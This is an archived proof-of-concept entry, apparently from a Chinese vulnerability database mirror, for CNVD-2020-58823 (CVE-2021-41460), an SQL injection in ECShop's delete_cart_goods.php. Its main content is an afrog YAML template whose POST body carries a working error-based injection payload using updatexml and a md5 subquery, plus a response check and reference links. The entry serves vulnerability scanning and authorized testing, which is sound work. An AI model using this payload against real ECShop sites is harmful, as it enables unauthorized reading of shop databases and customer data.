---
title: 'CNVD-2020-58823: ecshop-delete-cart-goods-sqli'
cve: ''
severity: 高危
type: ''
vendor: shopex
product: ecshop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-58823.yaml
biupoc_url: https://poc.biu.life/ti/eEVCtm5XguVEMjipLWGz5YutrKAsucFATHQGgTSwxtod659PVkH7JDuA83M9fOSExyZtZEUF06NnQFx-rgA8XvnSvWl19Q
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58823
- https://nvd.nist.gov/vuln/detail/CVE-2021-41460
- https://github.com/advisories/GHSA-4wmj-crxg-xx43
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/ecshop-cnvd-2020-58823-sqli.yml
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-410-sql-injection_23779
- https://s4e.io/tools/ecshop-sql-injection-cve-2021-41460
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-41460.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-899436
- https://stack.chaitin.com/vuldb/detail/7f558dd3-ef9c-4a44-a794-dae6105e1d26
- https://www.cve.org/CVERecord?id=CVE-2021-41460
---

# CNVD-2020-58823: ecshop-delete-cart-goods-sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eEVCtm5XguVEMjipLWGz5YutrKAsucFATHQGgTSwxtod659PVkH7JDuA83M9fOSExyZtZEUF06NnQFx-rgA8XvnSvWl19Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ecshop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ecshop存在SQL注入漏洞，攻击者可以通过构造恶意请求获取数据库信息。

## PoC

```yaml
id: CNVD-2020-58823

info:
  name: ecshop-delete-cart-goods-sqli
  author: 凉风(http://webkiller.cn/)
  severity: high
  verified: true
  description: |
    ecshop存在SQL注入漏洞，攻击者可以通过构造恶意请求获取数据库信息。
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2020-58823
  tags: cnvd,cnvd2020,ecshop,sqli
  created: 2020/12/15

set:
  r1: randomInt(40000, 44800)
rules:
  r0:
    request:
      method: POST
      path: /delete_cart_goods.php
      body: id=0||(updatexml(1,concat(0x7e,(select%20md5({{r1}})),0x7e),1))
    expression: response.status == 200 && response.body.bcontains(bytes(substr(md5(string(r1)), 0, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2020-58823-ecshop-delete-cart-goods-sqli.yaml`](../../pocs/2025/2025_cnvd-2020-58823-ecshop-delete-cart-goods-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-58823.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58823
- https://nvd.nist.gov/vuln/detail/CVE-2021-41460
- https://github.com/advisories/GHSA-4wmj-crxg-xx43
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/ecshop-cnvd-2020-58823-sqli.yml
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-410-sql-injection_23779
- https://s4e.io/tools/ecshop-sql-injection-cve-2021-41460
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-41460.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-899436
- https://stack.chaitin.com/vuldb/detail/7f558dd3-ef9c-4a44-a794-dae6105e1d26
- https://www.cve.org/CVERecord?id=CVE-2021-41460
